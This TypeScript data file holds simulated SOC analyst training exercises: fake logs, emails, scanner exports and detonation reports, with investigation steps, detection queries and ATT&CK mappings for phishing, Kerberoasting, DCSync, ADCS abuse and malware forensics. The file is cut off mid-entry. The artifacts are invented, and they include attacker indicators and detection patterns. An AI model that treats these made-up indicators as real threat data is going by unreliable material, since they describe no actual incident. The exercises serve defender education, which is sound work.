// Batch B depth live examples — SIMULATED artifacts, answer-free practice.
import type { LiveExampleMap } from './types'

export const DEPTH_LIVE_EXAMPLES: LiveExampleMap = {
 "d101-01": {
  "title": "Cryptography and PKI for Analysts — live artifact",
  "format": "table",
  "source": "TLS handshake capture (SIMULATED training data)",
  "tier": "L1",
  "artifact": "host=payroll.corp.example ip=203.0.113.44\nsubject=CN=payroll.corp.example\nissuer=CN=FreeCert DV CA O=Unknown\nnotBefore=2026-12-30 notAfter=2027-03-30\nserial=04:9A:71:22  key=ECDSA P-256\nbaseline issuer for this host: Corp Internal CA",
  "spots": [
   {
    "field": "issuer",
    "value": "FreeCert DV CA",
    "tone": "signal",
    "why": "Issuer differs from internal baseline"
   },
   {
    "field": "host",
    "value": "payroll.corp.example",
    "tone": "pivot",
    "why": "Name to pivot in DNS and proxy logs"
   },
   {
    "field": "key",
    "value": "ECDSA P-256",
    "tone": "normal",
    "why": "Modern key type, not itself suspicious"
   },
   {
    "field": "ip",
    "value": "203.0.113.44",
    "tone": "context",
    "why": "Egress destination to scope"
   }
  ],
  "steps": [
   "Capture the chain: Serial, issuer and dates recorded; issuer differs from the 90-day baseline for this hostname.",
   "Check scope: SIEM query shows 3 hosts received the new certificate, all via one egress proxy; no change ticket exists.",
   "Falsify migration: IT confirms no CA migration; DNS answer for the name also changed two hours earlier."
  ],
  "baseline": "Stable internal CA across hosts is normal; new public ca, first seen today warrants investigation.",
  "pivotQuery": {
   "dialect": "CLI",
   "label": "Certificate history lookup",
   "query": "openssl s_client -connect payroll.corp.example:443 -servername payroll.corp.example </dev/null 2>/dev/null | openssl x509 -noout -issuer -serial -dates"
  },
  "trap": {
   "myth": "Calling a hash \"encryption\" and implying secrecy",
   "reality": "It does not by itself prove interception; a legitimate migration could explain it."
  },
  "takeaway": "On shift, crypto evidence is mostly comparison: expected issuer, name, dates and signer versus what actually appeared.",
  "tryView": {
   "view": "network",
   "label": "Inspect TLS certificates in Network"
  },
  "attck": [
   "T1553.004",
   "T1573"
  ]
 },
 "d101-02": {
  "title": "Security Architecture and Zero Trust in Practice — live artifact",
  "format": "log",
  "source": "Firewall deny log (SIMULATED training data)",
  "tier": "L1",
  "artifact": "src=10.24.8.51 (WS-4417) dst=10.10.2.10 (DC-02) dport=445 action=DENY rule=SEG-WS-TO-DC\nsrc=10.24.8.51 dst=10.30.4.20 (BACKUP-01) dport=445 action=DENY rule=SEG-WS-TO-BKP\nsrc=10.24.8.51 dst=203.0.113.9 dport=443 action=ALLOW rule=EGRESS-WEB",
  "spots": [
   {
    "field": "action",
    "value": "DENY rule=SEG-WS-TO-DC",
    "tone": "signal",
    "why": "Segmentation blocked DC access"
   },
   {
    "field": "src",
    "value": "10.24.8.51",
    "tone": "pivot",
    "why": "Host to scope across logs"
   },
   {
    "field": "dport",
    "value": "443 action=ALLOW",
    "tone": "context",
    "why": "Web egress remained open"
   },
   {
    "field": "dst",
    "value": "BACKUP-01",
    "tone": "normal",
    "why": "Backup zone correctly unreachable"
   }
  ],
  "steps": [
   "Reachability check: Firewall denies show SMB to DC-02 and BACKUP-01 blocked; no successful zone crossings in 24h.",
   "Identity check: The logged-on user has no privileged groups; no successful privileged logons from this host.",
   "Egress check: One allowed 443 session to a rare external IP needs content review before closure."
  ],
  "baseline": "Denied by segmentation rule is normal; allowed and successful warrants investigation.",
  "pivotQuery": {
   "dialect": "SPL",
   "label": "Zone-crossing attempts by host",
   "query": "index=firewall src=10.24.8.51 action=DENY | stats count by dst, dport, rule"
  },
  "trap": {
   "myth": "Treating \"inside the network\" as trusted in a Zero Trust estate",
   "reality": "Denies do not prove the host is clean; they prove those paths were closed."
  },
  "takeaway": "Ask reachability first: architecture tells you whether you have a host ticket or an enterprise incident.",
  "tryView": {
   "view": "triage",
   "label": "Trace deny rules in Alert Triage"
  },
  "attck": [
   "T1046",
   "T1190"
  ]
 },
 "d101-03": {
  "title": "Governance, Risk and Compliance for the SOC — live artifact",
  "format": "table",
  "source": "GRC register export (SIMULATED training data)",
  "tier": "L1",
  "artifact": "RISK-118 asset=Payroll service scenario=Credential phishing leading to payment fraud\nlikelihood=High impact=High owner=Finance Systems Lead\ncontrols=MFA, DMARC reject, payment callback procedure\nsoc_evidence=3 BEC attempts/quarter, 1 mailbox rule created, 0 payments diverted",
  "spots": [
   {
    "field": "scenario",
    "value": "Credential phishing leading to payment fraud",
    "tone": "signal",
    "why": "Threat scenario driving likelihood"
   },
   {
    "field": "owner",
    "value": "Finance Systems Lead",
    "tone": "pivot",
    "why": "Named risk owner to notify"
   },
   {
    "field": "controls",
    "value": "MFA, DMARC reject",
    "tone": "normal",
    "why": "Controls credited when they hold"
   },
   {
    "field": "soc_evidence",
    "value": "3 BEC attempts/quarter",
    "tone": "context",
    "why": "Fresh evidence updating the register"
   }
  ],
  "steps": [
   "Impact framing: Target was payroll; callback procedure stopped diversion — control worked, threat is active.",
   "Register update: Third attempt this quarter raises likelihood evidence for RISK-118; owner notified.",
   "Audit trail: Ticket carries UTC timeline, rule details, session revocation and approver names."
  ],
  "baseline": "Evidence, verdict reasoning, UTC times is normal; \"looks fine\" with no artifacts warrants investigation.",
  "pivotQuery": {
   "dialect": "Audit",
   "label": "Ticket sample for control evidence",
   "query": "SELECT id, opened_utc, verdict, approver FROM tickets WHERE category='bec' ORDER BY opened_utc DESC"
  },
  "trap": {
   "myth": "Reporting only technical severity with no business impact",
   "reality": "Register entries do not prove controls work today; fresh evidence does."
  },
  "takeaway": "Your ticket is simultaneously an investigation record, a risk-register input and audit evidence.",
  "tryView": {
   "view": "frameworks",
   "label": "Map controls in Frameworks"
  },
  "attck": [
   "TA0001"
  ]
 },
 "d101-04": {
  "title": "Phishing Artifact Pack: Headers, URLs and Attachments — live artifact",
  "format": "eml",
  "source": "Gateway message trace (SIMULATED training data)",
  "tier": "L1",
  "artifact": "From: \"Payroll Team\" <payroll@corp-payroll.example>\nReply-To: helpdesk@secure-mail.example\nReturn-Path: <bounce@mailer-7.example>\nAuthentication-Results: spf=pass smtp.mailfrom=mailer-7.example; dkim=pass header.d=mailer-7.example; dmarc=fail header.from=corp-payroll.example\nSubject: Action required: verify bank details\nAttachment: Bank_Update.pdf.html (text/html, 18 KB)",
  "spots": [
   {
    "field": "dmarc",
    "value": "dmarc=fail",
    "tone": "signal",
    "why": "Alignment failure for visible From"
   },
   {
    "field": "From",
    "value": "corp-payroll.example",
    "tone": "pivot",
    "why": "Look-alike domain to block and search"
   },
   {
    "field": "spf",
    "value": "spf=pass",
    "tone": "normal",
    "why": "Passes for the sender domain itself"
   },
   {
    "field": "Attachment",
    "value": "Bank_Update.pdf.html",
    "tone": "context",
    "why": "Type mismatch: HTML posing as PDF"
   }
  ],
  "steps": [
   "Header read: From uses look-alike corp-payroll.example; DMARC fails; Reply-To points elsewhere.",
   "Attachment read: Bank_Update.pdf.html is an HTML credential form, not a PDF; hash is new to the tenant.",
   "Scope search: Gateway search finds 41 recipients, 2 clicks via proxy, 0 replies; purge and session checks launched."
  ],
  "baseline": "Pass with From alignment is normal; fail while spf/dkim pass for another domain warrants investigation.",
  "pivotQuery": {
   "dialect": "KQL",
   "label": "Sibling message search",
   "query": "EmailEvents | where SenderFromDomain == \"corp-payroll.example\" | summarize Recipients=dcount(RecipientEmailAddress), Messages=count()"
  },
  "trap": {
   "myth": "Trusting sender-supplied Authentication-Results stamps",
   "reality": "Headers alone do not prove any recipient clicked or entered credentials."
  },
  "takeaway": "Replayable verdicts come from headers, alignment, URL structure and scope — in that order.",
  "tryView": {
   "view": "mail",
   "label": "Inspect headers in Mail & Malware"
  },
  "attck": [
   "T1566.001",
   "T1566.002"
  ]
 },
 "d101-05": {
  "title": "Phishing Campaign Clustering and Response — live artifact",
  "format": "eml",
  "source": "Email security console export (SIMULATED training data)",
  "tier": "L1",
  "artifact": "cluster=PH-2027-014 lure=payroll-bank-update variants=6 domains=corp-payroll.example, payroll-verify.example\nsent=312 delivered=41 clicked=2 submitted=0 (no IdP anomaly)\nkit=html-form-v3 attachment_hash=9f2c…a41b send_window=07:58-08:04 UTC",
  "spots": [
   {
    "field": "cluster",
    "value": "PH-2027-014",
    "tone": "pivot",
    "why": "Campaign record linking waves"
   },
   {
    "field": "clicked",
    "value": "clicked=2",
    "tone": "signal",
    "why": "People needing reset and revocation"
   },
   {
    "field": "delivered",
    "value": "delivered=41",
    "tone": "context",
    "why": "True exposure past the gateway"
   },
   {
    "field": "submitted",
    "value": "submitted=0",
    "tone": "normal",
    "why": "No confirmed credential loss yet"
   }
  ],
  "steps": [
   "Cluster match: Kit structure and lure match PH-2027-014; treat as campaign wave two, not a new mystery.",
   "Pre-emptive purge: Search by kit hash and path template finds 17 delivered before user reports arrive.",
   "Identity watch: Previous clickers show no rules, no MFA changes, no anomalous sign-ins in 24h."
  ],
  "baseline": "Low single digits, fast reporting is normal; rising clicks, slow first report warrants investigation.",
  "pivotQuery": {
   "dialect": "KQL",
   "label": "Campaign exposure by domain",
   "query": "EmailEvents | where SenderFromDomain in (\"corp-payroll.example\",\"payroll-verify.example\") | summarize Delivered=count() by SenderFromDomain"
  },
  "trap": {
   "myth": "Closing at purge without identity follow-on checks",
   "reality": "Zero confirmed submissions is bounded by IdP visibility, not certainty."
  },
  "takeaway": "Campaign thinking converts forty tickets into one response with a funnel, a sequence and a trend.",
  "tryView": {
   "view": "mail",
   "label": "Cluster campaigns in Mail & Malware"
  },
  "attck": [
   "T1566"
  ]
 },
 "d101-06": {
  "title": "Vulnerability Language: CVE, CVSS and Exposure — live artifact",
  "format": "table",
  "source": "Vulnerability scanner export (SIMULATED training data)",
  "tier": "L1",
  "artifact": "asset=vpn-gw-02.corp.example cve=CVE-2026-41001 cvss=9.8 vector=CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H\nexploit=known-exploited, public PoC  exposure=internet-facing  fix=vendor patch available\nlog_evidence=214 probe requests to /dana-na/ in 24h from 37 sources",
  "spots": [
   {
    "field": "cvss",
    "value": "cvss=9.8",
    "tone": "signal",
    "why": "Critical remotely exploitable severity"
   },
   {
    "field": "asset",
    "value": "vpn-gw-02.corp.example",
    "tone": "pivot",
    "why": "Exposed asset to patch and hunt"
   },
   {
    "field": "exploit",
    "value": "known-exploited",
    "tone": "context",
    "why": "In-the-wild status raising urgency"
   },
   {
    "field": "fix",
    "value": "vendor patch available",
    "tone": "normal",
    "why": "Remediation path exists"
   }
  ],
  "steps": [
   "Exposure check: Gateway is internet-facing and on the vulnerable build; fix exists.",
   "Exploitation check: Probes present, no successful admin logons or config changes found.",
   "Escalation: Emergency patch window requested with impact statement; WAF virtual-patch rule deployed meanwhile."
  ],
  "baseline": "Exploited + exposed first is normal; score-only ordering warrants investigation.",
  "pivotQuery": {
   "dialect": "SPL",
   "label": "Exploitation probes against gateway",
   "query": "index=waf dest=vpn-gw-02 uri_path=\"/dana-na/*\" | stats count by src_ip"
  },
  "trap": {
   "myth": "Prioritising by CVSS number alone",
   "reality": "Probes do not prove successful exploitation; check auth and config-change logs."
  },
  "takeaway": "Severity times exploitability times exposure is the priority equation to argue with.",
  "tryView": {
   "view": "vulns",
   "label": "Triage CVEs in Vulnerabilities"
  },
  "attck": [
   "T1190"
  ]
 },
 "d201-01": {
  "title": "Kerberoasting Detection and Response — live artifact",
  "format": "log",
  "source": "Domain controller Security log (SIMULATED training data)",
  "tier": "L2",
  "artifact": "EventID=4769 Account=j.mensah Client=10.24.8.77 ServiceName=MSSQLSvc/db-04.corp.example:1433 TicketEncryptionType=0x17 (RC4-HMAC)\nEventID=4769 Account=j.mensah ServiceName=HTTP/intranet.corp.example TicketEncryptionType=0x17\nsummary: 43 distinct SPNs in 4 minutes, estate baseline=AES256 (0x12), account normal SPNs=3",
  "spots": [
   {
    "field": "TicketEncryptionType",
    "value": "0x17 (RC4-HMAC)",
    "tone": "signal",
    "why": "Downgrade enabling fast cracking"
   },
   {
    "field": "Account",
    "value": "j.mensah",
    "tone": "pivot",
    "why": "Requester to scope and contain"
   },
   {
    "field": "ServiceName",
    "value": "MSSQLSvc/db-04",
    "tone": "context",
    "why": "High-value service targeted"
   },
   {
    "field": "baseline",
    "value": "AES256 (0x12)",
    "tone": "normal",
    "why": "Estate norm the burst violates"
   }
  ],
  "steps": [
   "Pattern read: RC4 encryption, database and backup SPNs, workstation source, outside the account baseline.",
   "Privilege map: Two targeted service accounts hold backup-operator rights; passwords set in 2021, human-chosen.",
   "Containment: Sessions revoked, service passwords rotated to gMSA, host isolated for credential-theft hunt."
  ],
  "baseline": "AES256 across estate is normal; rc4-hmac burst from workstation warrants investigation.",
  "pivotQuery": {
   "dialect": "KQL",
   "label": "RC4 TGS cardinality by account",
   "query": "SecurityEvent | where EventID == 4769 and TicketEncryptionType == \"0x17\" | summarize SPNs=dcount(ServiceName) by Account, bin(TimeGenerated, 10m)"
  },
  "trap": {
   "myth": "Alerting on any 4769 without baseline or encryption type",
   "reality": "4769s do not prove any password was cracked; that happens offline."
  },
  "takeaway": "Read 4769s as a pattern — encryption, cardinality, source, privilege — never as single events.",
  "tryView": {
   "view": "triage",
   "label": "Pivot SPN tickets in Alert Triage"
  },
  "attck": [
   "T1558.003"
  ]
 },
 "d201-02": {
  "title": "DCSync, Delegation Abuse and Replication Rights — live artifact",
  "format": "log",
  "source": "Domain controller Security log (SIMULATED training data)",
  "tier": "L2",
  "artifact": "EventID=4662 Account=svc-backup2 Object=DC=corp,DC=example AccessMask=0x100\nProperties={1131f6aa-9c07-11d1-f79f-00c04fc2dcd2} (DS-Replication-Get-Changes-All)\nSource=10.24.9.31 (WS-9021) baseline replicators=DC-01, DC-02, sync-svc from 10.10.2.50",
  "spots": [
   {
    "field": "Properties",
    "value": "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2",
    "tone": "signal",
    "why": "Get-Changes-All replication GUID"
   },
   {
    "field": "Account",
    "value": "svc-backup2",
    "tone": "pivot",
    "why": "Account whose grants to audit"
   },
   {
    "field": "Source",
    "value": "WS-9021",
    "tone": "context",
    "why": "Workstation source, not a DC"
   },
   {
    "field": "baseline",
    "value": "DC-01, DC-02",
    "tone": "normal",
    "why": "Legitimate replicators"
   }
  ],
  "steps": [
   "Right check: Account was granted replication-all three weeks earlier via ACL change with no ticket.",
   "Scope: 4662s cover the domain object; assume full hash exposure including krbtgt.",
   "Recovery plan: Domain recovery invoked: krbtgt double rotation, privileged resets, golden-ticket hunt."
  ],
  "baseline": "DCs and sync service on schedule is normal; workstation or new service account warrants investigation.",
  "pivotQuery": {
   "dialect": "KQL",
   "label": "Non-DC replication requests",
   "query": "SecurityEvent | where EventID == 4662 and Properties has \"1131f6aa\" | where Computer !in (\"DC-01\",\"DC-02\") | project TimeGenerated, Account, Computer"
  },
  "trap": {
   "myth": "Treating DCSync as a single-host incident",
   "reality": "4662 shows the right was exercised; hash use must be hunted separately."
  },
  "takeaway": "Audit the grants, alert on their use, and price DCSync recovery honestly.",
  "tryView": {
   "view": "incidents",
   "label": "Trace replication in Incidents"
  },
  "attck": [
   "T1003.006"
  ]
 },
 "d201-03": {
  "title": "ADCS Abuse Detection: ESC Paths for Defenders — live artifact",
  "format": "log",
  "source": "CA enrollment log (SIMULATED training data)",
  "tier": "L2",
  "artifact": "EventID=4887 Requester=CORP\\j.mensah Template=UserSmartcardLogon Serial=2A:41:9C:07\nSubjectAltName=UPN=administrator@corp.example Disposition=Issued\nTemplate flags: enrollee-supplies-subject=YES enrolment=Authenticated Users approval=NO",
  "spots": [
   {
    "field": "SubjectAltName",
    "value": "administrator@corp.example",
    "tone": "signal",
    "why": "Certificate names a privileged other"
   },
   {
    "field": "Requester",
    "value": "j.mensah",
    "tone": "pivot",
    "why": "Enrollee to scope and contain"
   },
   {
    "field": "Template",
    "value": "UserSmartcardLogon",
    "tone": "context",
    "why": "Template to disable and audit"
   },
   {
    "field": "approval",
    "value": "approval=NO",
    "tone": "normal",
    "why": "Missing control enabling abuse"
   }
  ],
  "steps": [
   "Issuance read: 4887 shows SAN mismatch, supplied-subject template, no approval step.",
   "Use hunt: 4768 certificate logon as administrator from the same workstation 20 minutes later.",
   "Response: Certificate revoked by serial, template disabled, admin password reset, CA database searched for prior mismatches."
  ],
  "baseline": "Matches requester identity is normal; names privileged other account warrants investigation.",
  "pivotQuery": {
   "dialect": "KQL",
   "label": "Certificate logons by serial",
   "query": "SecurityEvent | where EventID == 4768 | where CertificateSerialNumber == \"2A419C07\" | project TimeGenerated, Account, IpAddress"
  },
  "trap": {
   "myth": "Fixing the template but leaving issued admin certificates valid",
   "reality": "Issuance does not prove the certificate was used; hunt 4768 logons by serial."
  },
  "takeaway": "Audit issuance policy like logon policy — because attackers use it as one.",
  "tryView": {
   "view": "detections",
   "label": "Review ADCS rules in Detections"
  },
  "attck": [
   "T1649"
  ]
 },
 "d201-04": {
  "title": "Vulnerability Prioritisation: CVSS, EPSS, KEV and Exposure — live artifact",
  "format": "table",
  "source": "Vuln management platform (SIMULATED training data)",
  "tier": "L2",
  "artifact": "asset=vpn-gw-02 cve=CVE-2026-41001 cvss=9.8 epss=0.71 kev=YES exposure=internet age=2d tier=0\nasset=file-07 cve=CVE-2026-39877 cvss=9.1 epss=0.004 kev=NO exposure=internal age=41d tier=2\nasset=dc-02 cve=CVE-2026-40210 cvss=7.5 epss=0.38 kev=NO exposure=identity-tier age=6d tier=1",
  "spots": [
   {
    "field": "kev",
    "value": "kev=YES",
    "tone": "signal",
    "why": "Confirmed exploitation override"
   },
   {
    "field": "asset",
    "value": "vpn-gw-02",
    "tone": "pivot",
    "why": "Tier 0 asset to patch first"
   },
   {
    "field": "epss",
    "value": "epss=0.71",
    "tone": "context",
    "why": "Very high exploitation probability"
   },
   {
    "field": "tier",
    "value": "tier=2",
    "tone": "normal",
    "why": "Internal low-EPSS finding waits its cycle"
   }
  ],
  "steps": [
   "Tiering: 3 Tier 0 (KEV plus internet), 28 Tier 1, rest standard cycle — argument ends.",
   "Compensation: WAF virtual patch on gateway while emergency window is scheduled.",
   "Validation: Rescan after patching confirms Tier 0 zero; age metrics updated."
  ],
  "baseline": "KEV/exposed, then EPSS/criticality is normal; raw cvss descending only warrants investigation.",
  "pivotQuery": {
   "dialect": "Audit",
   "label": "Tier 0 ageing report",
   "query": "SELECT asset, cve, age_days FROM vuln_queue WHERE tier=0 ORDER BY age_days DESC"
  },
  "trap": {
   "myth": "Sorting the queue by CVSS alone",
   "reality": "Scores prioritise; they do not prove exploitation of your assets."
  },
  "takeaway": "Patch what attackers are using against what they can reach — first, provably.",
  "tryView": {
   "view": "vulns",
   "label": "Prioritise EPSS/KEV in Vulnerabilities"
  },
  "attck": [
   "T1190"
  ]
 },
 "d201-05": {
  "title": "SBOM, Dependency and Container Scanning — live artifact",
  "format": "table",
  "source": "SBOM platform export (SIMULATED training data)",
  "tier": "L2",
  "artifact": "component=libxml2 version=2.11.4 cve=CVE-2026-41500 epss=0.44 kev=NO\nservices=checkout-api (internet), invoice-worker (internal), image=base/debian:12.5\nfixed_version=2.11.7 reachability=parser reachable in checkout-api",
  "spots": [
   {
    "field": "component",
    "value": "libxml2 version=2.11.4",
    "tone": "signal",
    "why": "Vulnerable component version present"
   },
   {
    "field": "services",
    "value": "checkout-api (internet)",
    "tone": "pivot",
    "why": "Exposed service to mitigate first"
   },
   {
    "field": "fixed_version",
    "value": "2.11.7",
    "tone": "context",
    "why": "Remediation target exists"
   },
   {
    "field": "reachability",
    "value": "parser reachable",
    "tone": "normal",
    "why": "Code path callable, priority stands"
   }
  ],
  "steps": [
   "Inventory query: SBOM search finds 2 services on vulnerable versions, 1 internet-facing and reachable.",
   "Mitigation: WAF rule and upload-size limit on checkout-api while rebuild proceeds.",
   "Verification: New image SBOM shows fixed version; registry policy blocks old digest."
  ],
  "baseline": "Build-generated SBOM per deployed image is normal; hand-pushed images with no sbom warrants investigation.",
  "pivotQuery": {
   "dialect": "CLI",
   "label": "SBOM component search",
   "query": "sbomctl query --component libxml2 --version \"<2.11.7\" --format table"
  },
  "trap": {
   "myth": "Grepping repos while running images differ",
   "reality": "SBOM presence does not prove runtime loading; confirm with service evidence."
  },
  "takeaway": "Know your components before the disclosure, or spend the incident finding out.",
  "tryView": {
   "view": "vulns",
   "label": "Inspect exposure in Vulnerabilities"
  },
  "attck": [
   "T1195.002"
  ]
 },
 "d301-01": {
  "title": "Memory Forensics: Processes, Injection and Hidden Code — live artifact",
  "format": "cli",
  "source": "Memory triage export (SIMULATED training data)",
  "tier": "L3",
  "artifact": "PID=4212 PPID=1180 Name=svchost.exe Path=C:\\Users\\Public\\svchost.exe Cmd=\"svchost.exe -k netsvcs\"\nPID=4212 region=0x1F0000 size=64KB protect=PAGE_EXECUTE_READWRITE backing=none thread_start=0x1F0140\nPID=4212 conn=203.0.113.66:443 state=ESTABLISHED\nPID=980 PPID=720 Name=svchost.exe Path=C:\\Windows\\System32\\svchost.exe signer=Microsoft",
  "spots": [
   {
    "field": "Path",
    "value": "C:\\Users\\Public\\svchost.exe",
    "tone": "signal",
    "why": "System name in user-writable path"
   },
   {
    "field": "PID",
    "value": "PID=4212",
    "tone": "pivot",
    "why": "Process owning region and connection"
   },
   {
    "field": "backing",
    "value": "backing=none",
    "tone": "context",
    "why": "Unbacked executable memory"
   },
   {
    "field": "signer",
    "value": "signer=Microsoft",
    "tone": "normal",
    "why": "Legitimate svchost for contrast"
   }
  ],
  "steps": [
   "Memory capture: Image taken before isolation reboot; hash and clock offset recorded.",
   "Process triage: PID 4212 runs from Public folder with unbacked RWX region and the C2 connection.",
   "Extraction: Region dumped, strings reveal config and mutex; hash shared for fleet hunt."
  ],
  "baseline": "System32, services parent, signed is normal; user-writable path, office parent warrants investigation.",
  "pivotQuery": {
   "dialect": "CLI",
   "label": "Memory process and region triage",
   "query": "vol -f mem.raw windows.pslist && vol -f mem.raw windows.malfind --pid 4212"
  },
  "trap": {
   "myth": "Rebooting before capture and losing fileless evidence",
   "reality": "Listing alone does not identify the payload family; dump and analyse regions."
  },
  "takeaway": "Memory answers what was running and hiding; capture it before it evaporates.",
  "tryView": {
   "view": "terminal",
   "label": "Query process memory in SIEM Terminal"
  },
  "attck": [
   "T1055"
  ]
 },
 "d301-02": {
  "title": "Disk Forensics: MFT, USN Journal and Deleted Files — live artifact",
  "format": "cli",
  "source": "Disk forensic export (SIMULATED training data)",
  "tier": "L3",
  "artifact": "MFT rec=88412 name=update.exe parent=Downloads deleted=YES size=412KB\n$SI created=2024-03-01T09:00:00Z modified=2024-03-01T09:00:00Z\n$FN created=2027-01-01T23:14:02Z modified=2027-01-01T23:14:02Z\nUSN 23:14:02 FILE_CREATE update.tmp; 23:14:05 RENAME update.tmp->update.exe; 23:21:40 FILE_DELETE update.exe",
  "spots": [
   {
    "field": "$FN created",
    "value": "2027-01-01T23:14:02Z",
    "tone": "signal",
    "why": "True creation contradicting backdate"
   },
   {
    "field": "name",
    "value": "update.exe",
    "tone": "pivot",
    "why": "File to correlate with execution artifacts"
   },
   {
    "field": "USN",
    "value": "RENAME update.tmp->update.exe",
    "tone": "context",
    "why": "Dropper rename sequence"
   },
   {
    "field": "deleted",
    "value": "deleted=YES",
    "tone": "normal",
    "why": "Record survives deletion for analysis"
   }
  ],
  "steps": [
   "MFT read: Record survives deletion; $FN times place creation at 23:14, $SI claims 2024.",
   "USN sequence: Create as .tmp, rename to .exe, delete seven minutes later.",
   "Execution corroboration: Prefetch and Amcache confirm run at 23:15 with matching hash."
  ],
  "baseline": "$SI and $FN broadly agree is normal; $si years older than $fn warrants investigation.",
  "pivotQuery": {
   "dialect": "CLI",
   "label": "MFT timeline extraction",
   "query": "MFTECmd.exe -f $MFT --csv out && grep update.exe out/*.csv"
  },
  "trap": {
   "myth": "Trusting Explorer timestamps without $FN comparison",
   "reality": "Metadata does not prove execution; correlate prefetch/Amcache/EDR."
  },
  "takeaway": "Filesystem receipts outlive the files; read both timestamp sets and the journal.",
  "tryView": {
   "view": "terminal",
   "label": "Review timeline artifacts in SIEM Terminal"
  },
  "attck": [
   "T1070.004"
  ]
 },
 "d301-03": {
  "title": "Event Log Forensics: EVTX Gaps, Clearing and Carving — live artifact",
  "format": "log",
  "source": "SIEM ingestion audit (SIMULATED training data)",
  "tier": "L3",
  "artifact": "host=WS-9021 channel=Security last_forwarded_record=881204 at 23:12:44Z\nnext_forwarded_record=881261 at 23:31:09Z gap=56 records\nEventID=1102 user=svc-backup2 channel=Security at 23:30:51Z (forwarded)\nSysmon channel continuous through window, 412 records",
  "spots": [
   {
    "field": "EventID",
    "value": "1102",
    "tone": "signal",
    "why": "Audit log cleared event"
   },
   {
    "field": "host",
    "value": "WS-9021",
    "tone": "pivot",
    "why": "Host whose window to reconstruct"
   },
   {
    "field": "gap",
    "value": "gap=56 records",
    "tone": "context",
    "why": "Bounded missing evidence"
   },
   {
    "field": "Sysmon",
    "value": "Sysmon channel continuous",
    "tone": "normal",
    "why": "Surviving channel covering window"
   }
  ],
  "steps": [
   "Gap proof: Record jump bounds 56 missing records between 23:12 and 23:31.",
   "Surviving channels: Sysmon process and network records cover the window; PowerShell logs add commands.",
   "Carving: Unallocated evtx chunks recover 41 of 56 records with valid CRCs."
  ],
  "baseline": "Sequential IDs, steady forwarding is normal; id jump plus 1102 clear event warrants investigation.",
  "pivotQuery": {
   "dialect": "KQL",
   "label": "Record gap detection",
   "query": "SecurityEvent | where Computer==\"WS-9021\" | sort by EventRecordId asc | extend Gap=EventRecordId-prev(EventRecordId) | where Gap>1"
  },
  "trap": {
   "myth": "Treating cleared logs as end of investigation",
   "reality": "Gap arithmetic does not reveal missing record contents; carve or use other channels."
  },
  "takeaway": "Logs attackers clear locally should already exist somewhere they cannot reach.",
  "tryView": {
   "view": "terminal",
   "label": "Hunt EVTX gaps in SIEM Terminal"
  },
  "attck": [
   "T1070.001"
  ]
 },
 "d301-04": {
  "title": "Malware Static Triage: PE Structure, Strings and Imports — live artifact",
  "format": "cli",
  "source": "Static triage tool output (SIMULATED training data)",
  "tier": "L3",
  "artifact": "file=invoice_viewer.exe sha256=9f2c…a41b size=412KB signer=none compile=2027-01-01\nsections: .text 18KB entropy=6.1, .rsrc 380KB entropy=7.92, entry in .rsrc\nimports: LoadLibraryA, GetProcAddress, VirtualAlloc (only 3)\nstrings: hxxp://cdn-files.example/a, Global\\Mtx_8841, %APPDATA%\\upd\\svc.exe",
  "spots": [
   {
    "field": "entropy",
    "value": "entropy=7.92",
    "tone": "signal",
    "why": "Packed or encrypted resource section"
   },
   {
    "field": "sha256",
    "value": "9f2c…a41b",
    "tone": "pivot",
    "why": "Sample identity for prevalence hunt"
   },
   {
    "field": "imports",
    "value": "LoadLibraryA, GetProcAddress",
    "tone": "context",
    "why": "Resolver-only import pattern"
   },
   {
    "field": "signer",
    "value": "signer=none",
    "tone": "normal",
    "why": "Unsigned alone is weak evidence"
   }
  ],
  "steps": [
   "Structure: Entry point in high-entropy resource section, unsigned, fresh compile time.",
   "Capability: Resolver-only imports plus VirtualAlloc fit an unpacking loader.",
   "Leads: Mutex, staging path and URL extracted for fleet hunt before detonation."
  ],
  "baseline": "Rich capability-matching import table is normal; three resolver imports only warrants investigation.",
  "pivotQuery": {
   "dialect": "CLI",
   "label": "Static triage summary",
   "query": "file invoice_viewer.exe && strings -n 6 invoice_viewer.exe | head -50"
  },
  "trap": {
   "myth": "Attributing family from filename or one string",
   "reality": "Static traits do not prove payload behaviour; detonate safely."
  },
  "takeaway": "Static triage routes samples intelligently and harvests hunt leads before anything runs.",
  "tryView": {
   "view": "mail",
   "label": "Inspect static triage in Mail & Malware"
  },
  "attck": [
   "T1027"
  ]
 },
 "d301-05": {
  "title": "Dynamic Analysis and Malware Config Extraction — live artifact",
  "format": "cli",
  "source": "Detonation report (SIMULATED training data)",
  "tier": "L3",
  "artifact": "process: invoice_viewer.exe -> injects explorer.exe (PID 3310)\npersistence: HKCU\\Run\\UpdSvc = %APPDATA%\\upd\\svc.exe\nnetwork: DNS cdn-files.example, POST /api/v2/beacon every 60s jitter 20%\nconfig: campaign=FIN-8841 mutex=Global\\Mtx_8841 sleep=60 key_id=K7 version=2.4",
  "spots": [
   {
    "field": "config",
    "value": "campaign=FIN-8841",
    "tone": "signal",
    "why": "Campaign identifier for clustering"
   },
   {
    "field": "network",
    "value": "cdn-files.example",
    "tone": "pivot",
    "why": "C2 domain for retro-hunt"
   },
   {
    "field": "persistence",
    "value": "HKCU\\Run\\UpdSvc",
    "tone": "context",
    "why": "Persistence mechanism to hunt"
   },
   {
    "field": "sleep",
    "value": "sleep=60",
    "tone": "normal",
    "why": "Beacon interval parameter"
   }
  ],
  "steps": [
   "Behaviour: Injects explorer, writes Run-key persistence, beacons every 60 seconds.",
   "Config: Memory dump yields campaign FIN-8841, mutex and C2 path template.",
   "Retro-hunt: Proxy search finds two hosts beaconing to the C2 pattern last week."
  ],
  "baseline": "Regular interval with jitter, small POSTs is normal; human browsing bursts, varied paths warrants investigation.",
  "pivotQuery": {
   "dialect": "KQL",
   "label": "Retrospective C2 contact hunt",
   "query": "ProxyLogs | where Url has \"/api/v2/beacon\" | summarize Hosts=dcount(ClientIP), FirstSeen=min(TimeGenerated)"
  },
  "trap": {
   "myth": "Detonating with real network or credentials reachable",
   "reality": "Sandbox behaviour may differ on real hosts with different triggers."
  },
  "takeaway": "Detonate for config and behaviour, then hunt backwards with both.",
  "tryView": {
   "view": "mail",
   "label": "Review sandbox traces in Mail & Malware"
  },
  "attck": [
   "T1059"
  ]
 },
 "d301-06": {
  "title": "DFIR Artifact Exercise: One Host, Every Source — live artifact",
  "format": "cli",
  "source": "DFIR case index (SIMULATED training data)",
  "tier": "L3",
